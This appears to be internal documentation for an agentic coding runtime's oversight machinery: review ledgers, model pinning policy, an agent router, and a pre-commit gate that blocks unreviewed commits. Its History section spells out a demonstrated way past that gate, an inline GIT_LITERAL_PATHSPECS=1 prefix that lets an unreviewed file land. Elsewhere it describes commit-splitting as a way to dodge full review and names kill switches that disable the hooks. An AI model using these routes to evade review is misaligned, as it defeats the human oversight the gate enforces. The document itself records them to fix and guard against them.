outcome (e.g. a re-review after fixes now reports clean) **updates the ledger's entry for that
HEAD in place** rather than duplicating it. The one asymmetry: an unspecified/unknown outcome
call **never** overwrites an existing known outcome — a naive bare invocation can't silently
downgrade a recorded `blockers:4` back to "unknown."

### `plan_reviews.jsonl` line shape

Simpler and append-only — no update-in-place logic, because a plan is reviewed once per
revision in practice and nothing gates on this file's content (it's pure audit trail):

```json
{"ts": "...", "repo": "...", "plan": "...", "outcome": "clean"|"blockers", "blockers": <n>, "reviewer": "<slug>"}
```

The `reviewer` key is optional: it is written only when `--reviewer <slug>` (or
`--reviewer=<slug>`) is given. The slug is lower-case `[a-z0-9_-]`, 1 to 64 characters, not
starting with a hyphen; a missing, empty or malformed value is refused and nothing is written.
The last `--reviewer` on the line wins.

Recorded via:

```
python3 ~/.claude/hooks/record_plan_review.py <repo> --clean --plan <path>
python3 ~/.claude/hooks/record_plan_review.py <repo> --blockers <n> --plan <path>
python3 ~/.claude/hooks/record_plan_review.py <repo> --clean --plan <path> --reviewer <slug>
```

## `model_policy.json` / `model_policy.md`: the machine-readable policy behind the ladder

`~/.claude/knowledge/model_policy.json` is the single source of truth (`model_policy.md` is
explicitly documented as its stale-if-they-disagree companion explanation). Structure (the file's own `version` field
carries its date stamp):

- **`task_defaults`** — a tier per *kind of work*, not per agent: `poll_report`/`mechanical`/
  `drafting`/`sweeps`/`research_reading`/`browser_driving` sit on `haiku`/`sonnet`;
  `review_boundary`/`ranked_judgment`/`hard_debugging` sit on `opus`.
- **`agent_pins`** — every named runtime agent fixed to a specific model. The reviewers
  (`code-reviewer`, `plan-reviewer`), the oversight auditors, the department orchestrators and the
  sanctioned-Opus specialist seats listed in `CLAUDE.md` §10/§13 are pinned `opus`; implementers,
  mechanical agents, drafters and the scheduled watchers sit on `sonnet` or `haiku`. The
  `agent_pins` object in the file is the table. This is what stops a dispatch from silently inheriting whatever model the
  *parent* session happens to be running, the exact failure mode `CLAUDE.md` §1 warns about for
  unpinned catch-all agents.
- **`escalation`** — three named rules (`on_churn`, `on_demoted_reasoning`, `de_escalate`), kept
  word for word in `model_policy.json` because they're policy, not implementation detail.
- **`session_rules`** — `scheduled_session_model: "sonnet"`, `no_unattended_opus_loops: true` (an
  unattended job can't quietly default to an expensive model with nobody watching spend), and
  `review_ladder`, a six-item list that *is* this document's own subject matter in policy form; the items are in `model_policy.json`.
- **`effort_defaults`** — an effort level per kind of work, applied through the Workflow tool's
  `agent()` options (the Agent dispatch tool exposes no per-dispatch effort parameter on this
  client): `poll_report` is `low`; `mechanical`, `sweeps`, `drafting`, `research_reading` and
  `browser_driving` are `medium`; `review_boundary`, `ranked_judgment` and `hard_debugging` are
  `high`.

`~/.claude/hooks/model_pin_parity.py` (report-only, not a blocking gate) validates that every
agent file under `~/.claude/agents/` actually declares the model this policy pins it to, and
separately checks the sanctioned-Opus extension set here against the §13 oversight roster tables
(read from `knowledge/oversight_roster.md` once the contract shrink relocates them there, else
from `CLAUDE.md` §13 itself) — so the machine-readable policy and the human-readable contract can't silently
diverge from each other (`model_policy.md`'s own "Who consumes model_policy.json" section).

## Automatic agent call-in (router, path hints, Stop obligations) — added 2026-09-28

Operator: "i want agents to be called on or initiated mechanically when/where reasonable and
possible." Design: agentic-systems-architect, 2026-09-28. Three pieces, all text-only (no model
call, no dispatch, no operator card), all fail-open:

1. **Agent descriptions** (`agents/*.md` `description:`): "Use when <trigger>. <lane>. Not for
   <confused lane> (use <agent>)." Claude Code auto-delegates from these. Guarded by
   `hooks/tests/test_agent_descriptions.py` (≤300 chars each, ≤14K total, "Use proactively" only on
   plan-reviewer, agentic-systems-architect, trust-architect, no bare everyday trigger words).
2. **Prompt router** (`hooks/agent_router.py`, UserPromptSubmit): regex rules in
   `knowledge/agent_triggers.json` → one advisory line naming the agent. Silent on no match, on machine
   text (compaction summaries, scheduled prompts, >2,000 chars), when the prompt already names the
   agent, when that agent was already dispatched this session, and after one hint per agent per
   session. Tuned on a 30-day replay of 2,501 operator messages (≈1% fire rate).
3. **Path hints + Stop obligations** (opt-in: the public repo's template `settings.json` does not wire these or the prompt router; this runtime's own does) (`hooks/agent_router_path.sh` → `agent_router.py --path` on
   PostToolUse Write|Edit|MultiEdit; `hooks/agent_obligations.py` on Stop): editing an agent
   definition (→ agentic-systems-architect review + scorecard card) or writing a plan-named file
   (→ plan-reviewer; the plan rule matches plan-named FILES — not folder names — under a plans
   directory and skips handoffs, verdicts, reports, briefs, facts, findings and summaries) can record
   an obligation; a KB file gets a claims-verification hint only. Two refinements (token-efficiency
   plan P2.3): a plan is a "must" only when it names a high-tier path, directory or bare high-risk file
   name (`hooks/x.py`, `~/.claude/hooks/`, `schedules/`, `CLAUDE.md`, `settings.json`, plus the repo's
   own extra risk keywords) or runs past 150 lines, otherwise it only hints; and agent-definition
   edits give ONE hint per review unit (a unit starts at the first edit after the reviewer was last
   dispatched), while every distinct file edited in the unit keeps its own obligation row, so the Stop
   reminder names all of them. At Stop, an
   open obligation blocks ONCE; it clears on a completed or in-flight dispatch of the agent after the
   first edit, the plan-review ledger, or the file returning to HEAD, so one dispatch after the last
   edit clears every file of the unit. `stop_hook_active` always allows, and the reason tells the model to say so and stop if the file is
   not actually a plan or agent definition.

Kill switches: `CSA_DISABLE_HOOKS=1` (all hooks; honored by the settings.json command line before
the router starts) or `touch ~/.claude/.router_off` (these only; each call it silences is appended to
`.agent_router_state/router_off.jsonl`, so a bulk-edit window is on record).
State: `~/.claude/.agent_router_state/` (hinted keys and, per session, the review-unit marker
`<session>.units.json`) and `~/.claude/.agent_obligations/` (gitignored, per session).
Gate 3b also names the reviewer of record: a repo's `.claude/oversight/trust_surface.json` (or
`manifest.json` `security.trust_surface_globs`) makes the unreviewed-commit denial name
trust-architect; the same lookup (`precommit_review_gate.trust_surface_status`) feeds the classifier's
reviewer column (see "The reviewer column"). It only names the reviewer; which reviewer ran is still not
enforced (§10 gap), apart from the one `wrong-tier-reviewer` mismatch the attribution audit can see.

## History

<details>
<summary>History</summary>

These are the dated corrections, fix-round narratives and machine-state notes that used to sit
inline in the sections above. They are kept word for word, in their original order, grouped under
the section they came from. They are a record, not the rule: where one of them disagrees with the
sections above, the sections above are current.

Most dated narratives that used to sit here were removed in the 2026-10-21 prune (non-binding copy: `knowledge/archive/phase2_moved_2026-10-21.md`). What is kept is
cited from the sections above, or is binding.

### From `--rekey`: the GH #nnnn pathspec fix rounds (2026-09-23 to 2026-09-24)

**Corrected 2026-09-24 (GH #nnnn fix-round-4, R7-B2, cold trust-architect review): the paragraph
below previously claimed refusing-when-set closes the INLINE vector too. That claim is FALSE and is
corrected here, not merely flagged — `pathspec_env_vars_present()` reads `os.environ`, which an
inline `VAR=value` prefix on the commit line (`GIT_LITERAL_PATHSPECS=1 git commit -m x -- path`)
never populates for the HOOK's own process: the shell sets that assignment only in the environment
of the `git` child process it spawns, never in the PreToolUse hook's own environment, which sees the
unmodified command STRING and must parse it as text to notice the prefix at all. `e21.py` (fix-round-4
R7-B1's own repro set) demonstrates this live: an inline `GIT_LITERAL_PATHSPECS=1` prefix on the
commit line is ALLOWED by both HEAD and this fix, and an unreviewed file (`:(top)x.py`, matched only
under literal-pathspec semantics) lands. This is a real, demonstrated-live gap, not a hypothetical —
see `_PATHSPEC_ENV_VARS`'s own code comment in `precommit_review_gate.py`, which states this
correctly; this doc previously stated the opposite. Tracked as #nnnn.**

Also fixed in round 4: `record_review.py`'s module docstring previously called the byte-identical
SHA256 check ALONE "the actual safety boundary" for `--rekey`. That was already inaccurate as of
round 3 (the lossless-material check is equally load-bearing — see above) and is corrected in the
module text itself, not just in this doc.

### From "The fix-round discipline": the per-round ladder, superseded by batch reviews (2026-10-09)

The contract (`CLAUDE.md` §10) states that batch reviews replace these round-count rules; their
recording mechanics are still described in the sections above.

`CLAUDE.md` §10 (2026-08-20 addition) is explicit that round 1 of any review is full adversarial
Opus, but re-running a full Opus pass on *every* subsequent fix-and-recheck round is the wrong
default. Once round 1 finds blockers and they're fixed, the default next step is a **narrow,
targeted verification** — the same falsifiability discipline `CLAUDE.md` §6 requires everywhere
else: does a test go red without the specific fix and green with it, for exactly the reported
defect, with the existing suite still green overall.

Escalate back to a **full** re-review only when any of:

- The fix touches broad or risky logic beyond the narrow reported line.
- Two targeted-verification rounds have already passed without a full re-review (a hard cap, so
  a chain of narrow fixes can't quietly substitute for review forever).
- The diff's risk tier is `high`.

### From the review-round ceiling: the overcount correction (issue #nnnn)

The section heading was: "OVERCOUNT is also reachable — the unsafe direction, and an earlier version
of this doc claimed it was not".

**Correcting a false claim rather than deleting it**, because it was stated here confidently and
acted on. This section previously said undercounting was the ONLY direction and that a false HIGH
round "could never trigger a would-refuse for a chain that never ran that long." That is FALSE.

`paths_overlap` is union semantics: a call overlaps an entry if ANY path matches. So INDEPENDENT
chains that merely share one path are walked as a single chain. Reproduced directly — five
unrelated features, each with one blockers round, each touching `README.md`; a **brand-new sixth
feature's FIRST review derives round 6** and logs `total-round-cap-would-refuse`. True round: 1.

**The RULE, not the list** — stated this way because the enumeration kept growing, the same lesson
already applied to the spelling list above: overlap is union semantics evaluated in BOTH directions
against `paths=` telemetry, so ANY shared path merges chains, regardless of which side is broad.

That is reachable from the CALLER's pathspec — a shared hot file (`README.md`, `CLAUDE.md`), a
directory-scoped commit overlapping every sibling chain beneath it, a multi-path commit spanning two
open chains — and equally from the RECORDED side, which an earlier version of this section missed
entirely:

- **A directory-scoped pathspec in an EARLIER entry captures every later single-file call beneath
  it.** The caller names one brand-new file; no shared hot file, no directory in their own pathspec,
  no multi-path commit — none of the caller-side shapes applies, and it still overcounts.
  Reproduced: three entries recorded against `modules/estimate_engine_v3`, then a first review of
  `modules/estimate_engine_v3/brand_new_file.py` derives **4**. The live ledger carries **48
  distinct directory-shaped recorded paths** (`repo_tooling/demo_video` ×5,
  `_scripts/git-hooks/pre-push` ×10, `repo_tooling/google_ads` ×4, …), so this is live, not latent.
- **A multi-path "bridge" entry transitively merges two chains that never shared a path.** Chains
  `[x.py]` and `[y.py]` are independent until some entry records `[x.py, y.py]`; a later call of
  `['x.py']` alone then inherits y.py's rounds through the bridge. Reproduced: derives **3**.

A replay of the live 4,752-line ledger found **19 entries that would log a tripwire and 1 a
total-cap crossing**, with a peak derived round of 6 on a 9-path spec where 4 members independently
derived 6 and 5 derived 1 — the same commit, two answers.

**Consequence for the pre-enforcement fix:** it is broader than "special-case shared files."
Because both sides are evaluated, no fix that inspects only the caller's pathspec can be complete.

**Resolved by Phase 4.1 (2026-10-23):** the boundary test is now symmetric (`same_round_boundary`
looks at both sides, at least half of the union shared) and the chain is the largest group of
overlapping rows, so the shared-README reproduction derives 1 and the bridge entry no longer sums
two chains. The directory-scoped entry case is kept on purpose (a call on a file inside the
directory an open chain was scoped to is its continuation). The pins that asserted the defect were
rewritten when the fix landed, as they said they must be.

### Where the code and `CLAUDE.md` agree — and the one open disagreement (2026-08-30)

**One NAMED, OPEN disagreement as of 2026-08-30 (tracked as a blocking follow-up on CSA
#nnnn):** `hooks/audit_review_attribution.py` encodes "a legitimate review dispatch is used
exactly once — a pair cited twice is the cheapest possible forgery," and time-windows its lease
matching (default 1800s). The warm-re-review rule above makes both halves false by construction
for a legitimate warm chain (it re-cites round 1's identity pair, possibly hours later). Until
that auditor learns the exemption (successive `round=` values on one `prev=`-linked chain for
pair-reuse, plus the lease-time window for a re-cited round-1 identity), its `reused`/`unmatched`
verdicts need the warm-chain carve-out applied: Exempt ONLY (i) a `reused` or `unmatched` verdict
on an entry that is a successive `round=` value on a `prev=`-linked chain, where — for
`unmatched` — the cited (agent_id, tool_use_id) pair EXISTS somewhere in
`~/.claude/.agent_budget/spend.jsonl` (window-ignored; a pair that appears NOWHERE is a real
mismatch and is always relayed); and (ii) a `reused` or `unmatched` verdict on a warm-shaped entry whose ledger `ts=` predates
2026-08-31 (the field mandate's landing date) — a hard date, never "before the mandate existed".
Everything else in the verdict classes STANDS and is relayed — a `no-identity` entry is NEVER
exempt on this ground alone. A warm round's re-cited identity is the expected shape, not the
forgery signal.

</details>

## From CLAUDE.md §10: review mechanics (moved 2026-10-14)

Moved verbatim from the runtime contract's section 10 (review cadence); BINDING operating-contract text, read as the rule: `knowledge/contract/10_review_cadence.md` holds the first part and this section holds the rest. This text predates reviewer-of-record routing: the third field of `review_risk_tier.py`'s output names the reviewer for each tier (`knowledge/model_policy.json`).

Two Opus review points, and only two — reviews happen at boundaries, never on every miniscule edit:

Two bullets of the original list (the plan-review bar and the code-review boundary) are kept in the private operating-contract history, not here.

- **Plan review (before implementation).** An Opus `plan-reviewer` reviews the plan against the
  request and this operating contract, surfacing gaps, risks, and contradictions **before** any code
  is written. Do not start implementing a substantial plan un-reviewed.
  - **The review now runs BEFORE the commit, and is mechanically enforced** by gate 3b of the
    `PreToolUse:Bash` chain (`~/.claude/hooks/precommit_review_gate.py`, §7). A `git commit` is DENIED
    when the exact content it would land has no review on record. Clear it by reviewing, then:
    `python3 ~/.claude/hooks/record_review.py --pre-commit --clean --paths <the paths you are about
    to commit>` (or `--blockers <n>`, which keeps the gate CLOSED until they are fixed and re-reviewed
    — committing over a known blocker is precisely what the boundary exists to stop).
  - The review is keyed to a **digest of `git diff HEAD -- <the commit's own pathspec>`**, not to a
    filename. Edit a reviewed path afterwards and the gate re-fires, by design — that is different
    content. Scoping to the pathspec is also what makes it survivable in this multi-agent tree: other
    agents editing other files never invalidate your review.
  - **Degrades open, always.** Unresolvable repo, unreadable ledger, git error, or empty diff → allow.
    A review-tooling outage must never wedge a commit. It denies only on a confident positive finding.
  - **One denial recording can never clear**, and it is not the same as "unreviewed": a pathspec the
    hook cannot resolve — an unexpanded `$VAR`, an unquoted `$(...)`/backtick command substitution
    after `--`, or a leading `~` — DENIES with `unresolvable-pathspec`, not `unreviewed-commit`. Re-run
    the commit with literal, quoted paths; `record_review.py` cannot clear this one.
  - **Cost-gated by risk tier (built 2026-08-20 — the follow-up this section used to only promise).**
    Before dispatching `code-reviewer`, run
    `python3 ~/.claude/hooks/review_risk_tier.py <the pathspec about to be committed>`. It prints
    `TIER\treason`:
    - `trivial` (docs-only or lock-file-only — test-only changes are DELIBERATELY excluded from this
      tier, see the module: a diff that only deletes assertions or adds a skip is exactly what review
      exists to catch — and nothing touches a risk-sensitive path) — full Opus review MAY be replaced
      with a cheaper-model confirmatory pass PLUS the existing test suite/lint actually passing.
      **Never self-record `--clean` with no review of any kind** — a cheaper-model pass is the floor, not optional.
    - `high` (touches `hooks/`, `agents/` — ANY agent prompt, not just the two reviewer files —
      `schedules/` — ANY file under it, in any repo: its job prompts and plists drive UNATTENDED
      sessions that dispatch agents and land commits (added 2026-08-27) — `CLAUDE.md`
      itself at any depth, `settings.json`, `firestore.rules`/`storage.rules`/`allowlist.json`, or a path
      matching a money/auth/security/migration/deploy keyword — see the module for the full list) — full
      Opus adversarial review, unchanged, no shortcut.
    - `moderate` (the default — everything else, including test-only changes and an
      empty/unclassifiable pathspec) — full Opus review, unchanged.
    This is advisory, not a hard gate: `review_risk_tier.py` is a pure classifier consulted by the
    orchestrating agent, not wired into `pretooluse_bash.py`'s dispatcher — "was the right review TIER
    used" isn't observable from a `git commit` tool call the way "was A review recorded" is. Under-
    matching a HIGH pattern is a real remaining risk this classifier is deliberately biased against (a
    single risky path anywhere in a change forces HIGH); a mechanically-enforced version (recording
    which tier/model reviewed each commit and having gate 3b require full review for any HIGH-tier
    path) is a real, larger follow-up, not built here.
    **Anti-gaming (added round-2, 2026-08-20):** classify the FULL pathspec you are about to commit,
    never a subset chosen to obtain a cheaper tier, and never split one logical change into a
    docs/tests-only commit (self-cleared cheap) plus a code commit (reviewed) to dodge full review on
    the risky half — either is a bypass of this process, not a legitimate use of it.
- **Record the review OUTCOME, not just that one happened.** `~/.claude/hooks/record_review.py`'s
  ledger (`~/.claude/.review_state/last_reviewed`) is outcome-aware: `--clean` records that the review
  found no unresolved blocker-severity findings; `--blockers <n>` records that it found `n`. A call with
  no argument and no stdin `cwd` refuses (usage on stderr, nothing written, exit 2) and `--help` / `-h`
  prints the usage (GH #nnnn). So does a flag-only call with no `<repo>` and no stdin `cwd`/`project_dir`
  (`--clean`) would record the process cwd's HEAD (GH #nnnn). `--pre-commit`, `--rekey`, `--battery` and
  `--correct-identity` are exempt. A target with **no outcome flag**
  (`record_review.py <repo>`, or a stdin `cwd` payload) records an UNKNOWN outcome — it satisfies the "was HEAD reviewed at
  all" gate, and its consumer for a bare entry is nothing today (the old post-commit Stop gate is
  retired, and gate 3b's own pre-commit ledger consumer only cares whether an entry EXISTS, not its
  outcome, for this specific check). Whoever records a review boundary (normally the orchestrator,
  immediately after running `code-reviewer`) must still pass `--clean` or `--blockers <n>` based on the
  reviewer's ACTUAL findings — an unrecorded outcome makes the ledger useless for any FUTURE audit of
  review quality, which is the entire reason it exists. Full measurement history (the 67%-bare-entry era and its root cause): `~/.claude/knowledge/review_gate_incident_history.md` §4.

- **Churn telemetry rollup (built 2026-08-25, Phase 0 steps 3+5; metric 7 added 2026-09-04):**
  `python3 ~/.claude/hooks/churn_report.py --days 7` (or `--json`) renders the seven churn metrics
  from the live ledgers — plan-round plateaus, gate denials by day/reason (allowlisted gate hooks
  only), churn-flagged paths, the code-review catch rate split by era (precommit headline, legacy-sha
  beneath), spend/reap once Phase 0 step 2 lands, and review-round convergence (rounds-per-boundary
  and warm-round distributions from `round=`/`prev=`/`warm=` ledger fields, plus a warm-cap-refusal
  count). Metrics 1 and 4 are LIFETIME; `--days` windows metrics 2/3/5/6/7 only. This is the spend/churn oracle for the
  `agentic-systems-architect` agent.
